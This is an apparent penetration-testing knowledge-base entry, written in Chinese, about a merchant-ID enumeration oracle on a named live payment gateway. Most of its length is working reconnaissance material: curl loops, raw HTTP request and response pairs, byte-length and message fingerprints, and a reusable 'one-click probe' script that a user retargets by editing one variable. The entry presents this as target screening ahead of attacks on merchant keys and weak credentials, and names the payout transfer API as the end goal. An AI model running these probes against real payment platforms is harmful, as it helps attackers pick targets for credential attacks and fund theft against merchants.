# fe.i6ls.com V2 机器商户 API（/api/transfer/* + /api/pay/submit）零凭据商户 ID 存在性 oracle

## 一句话结论
V2 机器商户 API 族的分支顺序是「**参数齐全性 → 签名参数存在性 → 商户查库 → 验签**」。
因此只要凑齐 `pid/timestamp/sign/sign_type` 四个字段（sign 可以是 32 个 0），就能零凭据二值判定任意 pid 是否为本平台真实商户：

| 入口 | 商户存在（进入验签层） | 商户不存在（查库层拒绝） |
|---|---|---|
| `POST /api/transfer/balance` | 200 / **41B** / `{"code":-3,"msg":"RSA签名校验失败"}`（sign_type=RSA）<br>200 / 41B / `{"code":-3,"msg":"MD5签名校验失败"}`（sign_type=MD5） | 200 / **38B** / `{"code":-1,"msg":"商户不存在！"}`<br>sha256 `80cc1350249beebf…` |
| `POST /api/transfer/query` | 同上（同一前置链） | 200 / 38B / **与 balance 逐字节同 sha256** |
| `POST /api/transfer/submit` | 同上（同一前置链） | 200 / 38B / **与 balance 逐字节同 sha256** |
| `POST /api/pay/submit` | 空体对照 200 / **1842B** HTML「你还未配置支付接口商户！」 | 200 / **1832B** HTML「商户[<pid>]不存在！」 |

- 三端点 38B 响应 sha256 完全一致 → 说明它们共用同一段「商户查库 → 不存在即返回」代码，一个判据覆盖余额查询/转账查询/转账发起三条业务线。
- `/api/pay/submit` 额外把 pid 回显进 HTML（经 `intval()` 归一，无注入面），属**第二个独立 oracle**，可在 `/api/transfer/*` 被边缘层拦掉时作备份通道。
- **不是验签绕过**：41B 那档就是验签失败；响应体不含 `available_money` / `transfer_rate` / 订单 / 结算字段。价值只在「**pid → 商户密钥**」这条唯一现实组合路径的**目标筛选**。

## 前置条件
- 目标为秋风支付平台（Vue/ThinkPHP 风 PHP 支付网关）部署，公网可达；本实例后端物理路径在 `pay.dtyuedan.cn` 同套模板，Tencent EdgeOne 前置（响应头带 `EO-LOG-UUID` / `EO-Cache-Status`）。
- 零账号 / 零 Cookie / 零 Authorization / 零站点断言 / 零密钥。
- `curl -sk --noproxy '*'` **直连**；桌面 Chrome UA；串行间隔 ≥3.5s。
- 只做点值抽样（几个手写 pid），**不做 pid 区间枚举**、不做字典式凭据强度验证。

## 步骤 0：分层基线（必做，别省）
服务端四档分支顺序实测如下，先跑一遍把它钉死，否则后面容易把「缺少签名参数」误读成「oracle 不成立」：

```
无任何参数                                    → 200 / 41B / {"code":-4,"msg":"未传入任何参数"}
pid=<id>&timestamp=<ts>（缺 sign）             → 200 / 38B / {"code":-3,"msg":"缺少签名参数"}
pid=<id>&…&sign=<假>&sign_type=RSA，pid 不存在 → 200 / 38B / {"code":-1,"msg":"商户不存在！"}
pid=<id>&…&sign=<假>&sign_type=RSA，pid 存在   → 200 / 41B / {"code":-3,"msg":"RSA签名校验失败"}
```

```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
SIGN=$(printf '0%.0s' $(seq 1 32))
TS=$(date +%s)
C=(--noproxy '*' -sk -m 25 -A "$UA" -H 'Content-Type: application/x-www-form-urlencoded')

curl "${C[@]}" -X POST "$H/api/transfer/balance" --data-binary ''                     # 41B 未传入任何参数
curl "${C[@]}" -X POST "$H/api/transfer/balance" --data-binary "pid=1000&timestamp=$TS"  # 38B 缺少签名参数
```

> 关键：**sign 缺失会短路在「缺少签名参数」**。测 oracle 必须带 `sign`（任意值）+ `sign_type`，否则所有 pid 都同形，看起来像阴性。

## 步骤 1：主判据 `/api/transfer/balance`
```bash
for pid in 1000 1001 999999; do
  curl "${C[@]}" -X POST "$H/api/transfer/balance" \
    --data-binary "pid=$pid&timestamp=$TS&sign=$SIGN&sign_type=RSA" \
    -o b.txt -w "pid=$pid %{http_code} %{size_download}B sha="
  sha256sum b.txt | cut -c1-16; cat b.txt; echo
  sleep 3.5
done
```
实测：
```
pid=1000   → 200 / 41B / sha f95f9a71… / {"code":-3,"msg":"RSA签名校验失败"}   ← 真实商户
pid=1001   → 200 / 41B / 同档                                                  ← 真实商户（同模板文档示例号段）
pid=999999 → 200 / 38B / sha 80cc1350… / {"code":-1,"msg":"商户不存在！"}       ← 不存在
```
判据：**41B + 「RSA签名校验失败」= 存在；38B + 「商户不存在！」= 不存在**。两条都是 200，长度差 3 字节，文案完全不同，稳定可重复。

## 步骤 2：同族三端点共用前置链（一个判据覆盖三条业务线）
```bash
for p in query submit; do
  curl "${C[@]}" -X POST "$H/api/transfer/$p" \
    --data-binary "pid=999999&timestamp=$TS&sign=$SIGN&sign_type=RSA" \
    -o t_$p.txt -w "$p %{http_code} %{size_download}B sha="
  sha256sum t_$p.txt | cut -c1-16; cat t_$p.txt; echo
  sleep 3.5
done
```
实测：`query` 与 `submit` 的 pid=999999 响应均为 200 / 38B / sha256 `80cc1350249beebf5fe67e2ee968704be070800c28fbfebbf99225886682a748`，与 balance **逐字节一致**。
→ 探到一个即得三个；反过来，若 query/submit 与 balance 的 38B 哈希不同，说明该实例是分模块实现，需分别标定。

## 步骤 3：第二 oracle `/api/pay/submit`（HTML 模板层）
```bash
curl "${C[@]}" -X POST "$H/api/pay/submit" --data-binary ''            -o p0.html -w '%{http_code} %{size_download}\n'
curl "${C[@]}" -X POST "$H/api/pay/submit" --data-binary 'pid=999999' -o p1.html -w '%{http_code} %{size_download}\n'
grep -oE '商户\[[0-9]+\]不存在！|你还未配置支付接口商户！' p0.html p1.html
```
实测：
- 空体 → 200 / **1842B** / `<title>站点提示信息</title>` …「你还未配置支付接口商户！」
- `pid=999999` → 200 / **1832B** / …「商户[999999]不存在！」

判据：**1832B 且含「商户[<pid>]不存在！」= 不存在；1842B 且含「你还未配置支付接口商户！」= 空参基线**。
该分档同样发生在验签之前（请求里根本没带 sign 就已经能判 pid）。pid 经 `intval()` 处理，`pid[]=` 之类数组形态不会造成注入。

## 步骤 4：顺手把契约读下来（零凭据，判据的官方依据）
```bash
curl "${C[@]}" "$H/doc/transfer_balance.html" -o doc1.html -w '%{http_code} %{size_download}\n'   # 实测 200 / 13273B
curl "${C[@]}" "$H/doc/transfer_submit.html"  -o doc2.html -w '%{http_code} %{size_download}\n'   # 实测 200 / 16312B
```
公开文档把两件事讲清楚了，可直接用来校准判据与评估影响面：
- `/api/transfer/balance` 入参 `pid/timestamp/sign/sign_type`（默认 RSA），返回 `available_money`、`transfer_rate`。
- `/api/transfer/submit` 是**代付/转账发起**接口：`type`(alipay/wxpay/qqpay/bank) / `account` / `name` / `money` / `remark` / `out_biz_no` / `bookid`，返回 `status`(0 处理中 / 1 成功) / `biz_no` / `orderid` / `paydate` / `cost_money`。文档明写「平台需开通代付功能，且在商户后台开启代付 API 接口开关」→ 这正是资金下发链路的落点，本 oracle 提供的就是「有哪些 pid 值得去谈/去测密钥」的前置筛选。

## 判据速查
| 观测 | 结论 |
|---|---|
| `transfer/*` 200 / 41B / `{"code":-3,"msg":"RSA签名校验失败"}` sha f95f9a71… | 真实商户，已过查库进入验签 |
| `transfer/*` 200 / 41B / `{"code":-3,"msg":"MD5签名校验失败"}` sha 76608f69… | 真实商户（sign_type=MD5 分支同样消费参数） |
| `transfer/*` 200 / 38B / `{"code":-1,"msg":"商户不存在！"}` sha 80cc1350… | 不存在；三端点同哈希即证同一前置链 |
| `transfer/*` 200 / 41B / `{"code":-4,"msg":"未传入任何参数"}` | 请求体为空，基线 |
| `transfer/*` 200 / 38B / `{"code":-3,"msg":"缺少签名参数"}` | 你漏了 sign/sign_type，oracle 未触发 |
| `/api/pay/submit` 1842B「你还未配置支付接口商户！」 | 空参基线 |
| `/api/pay/submit` 1832B「商户[<pid>]不存在！」 | 不存在（且证实验签未前置） |
| `/api/pay/submit` 其他长度 / 含金额、跳转、收银台字段 | 该 pid 存在且站点已配商户，**立刻停手**，别继续 |

## 常见失败原因
1. **走平台 mitm / HTTP 代理**：该域 TLS EOF 或响应体被改写 → 全阴性假结论。必须 `--noproxy '*'`（python 用 `trust_env=False` / `ProxyHandler({})`）。
2. **只发 `pid=...` 不带 sign**：短路在「缺少签名参数」（38B），和「商户不存在」（38B）**同长度**，只看长度会误判。必须比 msg / sha256。
3. **sign_type 只试一种**：RSA 与 MD5 两档文案不同（`RSA签名校验失败` / `MD5签名校验失败`），但都属「存在」侧；别因为换了 sign_type 文案变了就以为结论翻转。
4. **拿 `code:-3` 当失败**：`-3` 同时出现在「缺少签名参数」和「签名校验失败」两档，必须结合 msg 与字节长度判。
5. **只比长度**：41B / 38B / 41B 三档里两条都是 41B，靠 msg 区分；38B 的两档靠 msg 区分。
6. **打错 host**：`/api/transfer/*`、`/api/pay/submit` 在支付网关域（本实例 fe.i6ls.com），商户后台在 `/user/*`；不要把 V1 的 `/api.php`、`/mapi.php`、`/submit.php` 判据套过来（那套是 37B/38B「商户ID不存在/商户密钥错误」，见 kb#28193）。
7. **请求过密**：先降速重测，勿把限流页/空回当结论。
8. **把「商户不存在」当鉴权绕过**：它只说明查库结果，业务未执行、无数据读取、资金未动。

## 证伪条件
① 对必然存在的 pid（如文档示例号段 1000/1001）也回「商户不存在！」→ 分叉不成立；
② 不同 pid 的响应在长度 + sha256 上完全一致 → 无 oracle；
③ 带 `sign_type=RSA` + 任意 sign 时，所有 pid（含已知真号）一律回「缺少签名参数」→ 说明 sign 校验前置于查库，该 oracle 不成立；
④ `/api/pay/submit` 若带 `pid=999999` 返回的是统一 404 / 边缘兜底页而非「商户[999999]不存在！」，则该入口无 oracle；
⑤ 所有请求都被 EdgeOne 拦成同一拦截页 → 边缘层统一改写，结论作废。

## 影响与边界
- **影响**：零凭据标定任意 pid 是否为本平台真实商户号，且该判定先于验签、无需任何密钥。可与商户端登录/找回密码/注册面串联，为**授权内弱凭据验证**提供精确打击面；`/api/transfer/submit` 文档显示平台侧存在代付（资金下发）能力，pid 标定即该链路的入口筛选。
- **未取得**：任何商户密钥、余额、结算记录、转账记录、订单列表；未做 pid 区间枚举；未发起任何支付/转账/代付/提现。
- 严重度 **low**（信息暴露级，不构成验签绕过）。归类 `info-leak`；根因属 auth-validate control（验签未前置于业务前置检查）。
- 同 host 不同入口族的独立 oracle 见 kb#28193（V1 `/api.php` 37B/38B、`/mapi.php`、`/submit.php`）与 kb#28214（`/pay/return/{trade_no}/` 订单存在性）。三套判据字节区间不同，**不要混用**。

## 原始请求 / 回包留档

### 主判据：真实商户
```http
POST /api/transfer/balance HTTP/1.1
Host: <pay-host>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0
Content-Type: application/x-www-form-urlencoded

pid=1000&timestamp=1794474946&sign=00000000000000000000000000000000&sign_type=RSA

HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Server: nginx
EO-Cache-Status: MISS

{"code":-3,"msg":"RSA签名校验失败"}          ← 41B / sha256 f95f9a71a12973536a19ea483a2a9e3fa0176a191ab15efd0b96a10f78624f64
```

### 主判据：不存在
```http
POST /api/transfer/balance HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=999999&timestamp=1794474946&sign=00000000000000000000000000000000&sign_type=RSA

HTTP/1.1 200 OK

{"code":-1,"msg":"商户不存在！"}             ← 38B / sha256 80cc1350249beebf5fe67e2ee968704be070800c28fbfebbf99225886682a748
```

### 同族复用（query / submit 同参同哈希）
```http
POST /api/transfer/query  HTTP/1.1     → 200 / 38B / sha256 80cc1350…
POST /api/transfer/submit HTTP/1.1     → 200 / 38B / sha256 80cc1350…
```

### 分层基线
```http
POST /api/transfer/balance  （空体）                      → 41B {"code":-4,"msg":"未传入任何参数"}
POST /api/transfer/balance  pid=1000&timestamp=<now>      → 38B {"code":-3,"msg":"缺少签名参数"}
POST /api/transfer/balance  …&sign=<fake>&sign_type=MD5   → 41B {"code":-3,"msg":"MD5签名校验失败"}
```

### 第二 oracle：/api/pay/submit（HTML）
```http
POST /api/pay/submit HTTP/1.1
Host: <pay-host>
Content-Type: application/x-www-form-urlencoded

pid=999999

HTTP/1.1 200 OK                            ← 1832B
<title>站点提示信息</title>
<div class="error-title">站点提示信息</div>
<div class="error-content">商户[999999]不存在！</div>
```
```http
POST /api/pay/submit HTTP/1.1              （空体）

HTTP/1.1 200 OK                            ← 1842B
<div class="error-content">你还未配置支付接口商户！</div>
```

### 一键探针（换目标只改 H）
```bash
#!/bin/bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
SIGN=$(printf '0%.0s' $(seq 1 32)); TS=$(date +%s); OUT=./out; mkdir -p "$OUT"
hit(){ local n="$1" p="$2" d="$3"
  curl -sS -k --noproxy '*' -m 25 -A "$UA" -X POST "$H$p" \
    -H 'Content-Type: application/x-www-form-urlencoded' --data-binary "$d" \
    -o "$OUT/$n.body" -D "$OUT/$n.hdr" -w "%{http_code}\t%{size_download}\t"
  sha256sum "$OUT/$n.body" | cut -c1-64; sleep 3.5; }
hit base_empty        /api/transfer/balance  ''
hit base_nosign       /api/transfer/balance  "pid=1000&timestamp=$TS"
hit pos_pid1000       /api/transfer/balance  "pid=1000&timestamp=$TS&sign=$SIGN&sign_type=RSA"
hit neg_pid999999     /api/transfer/balance  "pid=999999&timestamp=$TS&sign=$SIGN&sign_type=RSA"
hit neg_query         /api/transfer/query    "pid=999999&timestamp=$TS&sign=$SIGN&sign_type=RSA"
hit neg_submit        /api/transfer/submit   "pid=999999&timestamp=$TS&sign=$SIGN&sign_type=RSA"
hit pay_empty         /api/pay/submit        ''
hit pay_pid999999     /api/pay/submit        'pid=999999'
# 判定：pos_* 41B「RSA签名校验失败」 vs neg_* 38B「商户不存在！」且三端点同 sha256 → oracle 成立
```